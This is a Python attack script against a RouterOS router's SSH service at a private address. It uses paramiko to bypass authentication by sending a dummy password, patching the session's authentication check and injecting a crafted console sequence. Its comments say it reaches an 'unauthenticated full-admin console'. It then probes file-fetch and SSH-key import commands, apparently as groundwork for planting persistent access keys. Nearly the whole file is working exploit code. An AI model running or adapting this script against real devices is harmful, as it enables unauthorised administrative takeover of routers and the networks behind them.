#!/usr/bin/env python3
# i004: systematically discover the correct RouterOS file-write + ssh-key insert mechanics
# over the proven unauthenticated full-admin console. READ-ONLY discovery first.
import socket, time, re, sys
import paramiko

HOST, PORT = "10.5.0.1", 2222
identity = b"0"; mask = b"4294967295"; veof = b"\x04"

def admin_console():
    s = socket.create_connection((HOST, PORT), timeout=10)
    t = paramiko.Transport(s)
    t.banner_timeout = t.auth_timeout = t.channel_timeout = 10
    t.completion_event = None
    t.start_client(timeout=10)
    try:
        t.auth_password("-2", "x")
    except Exception:
        pass
    t.renegotiate_keys()
    try:
        t.is_authenticated = lambda: True
    except Exception:
        pass
    chan = t.open_session(timeout=10)
    chan.get_pty(term="vt100", width=200, height=50)
    chan.invoke_shell(); time.sleep(0.6)
    chan.send(identity + b"\x00" + mask + b"\x00" + veof + veof)
    buf = b""; end = time.time() + 12
    while time.time() < end:
        if chan.recv_ready():
            buf += chan.recv(65536)
            if b"\x1b[6n" in buf:
                chan.send(b"\x1b[24;80R"); buf = buf.replace(b"\x1b[6n", b"", 1)
            if b"] >" in buf:
                break
        time.sleep(0.02)
    return t, chan

def run(chan, cmd, settle=0.9, tmo=15):
    chan.send(cmd.encode() + b"\r")
    b = b""; end = time.time() + tmo
    while time.time() < end:
        if chan.recv_ready():
            b += chan.recv(65536)
            if b"] >" in b:
                break
        time.sleep(0.02)
    time.sleep(settle)
    while chan.recv_ready():
        b += chan.recv(65536)
    x = b.decode(errors="replace")
    x = re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1bZ", "", x)
    return x

if __name__ == "__main__":
    t, chan = admin_console()
    print("[+] unauth full-admin console up")
    probes = sys.argv[1:] or [
        "/tool fetch ?",
        "/user ssh-keys import",
        "/user ssh-keys add ?",
    ]
    for c in probes:
        print("\n===== CMD:", c, "=====")
        print(run(chan, c))
    t.close()
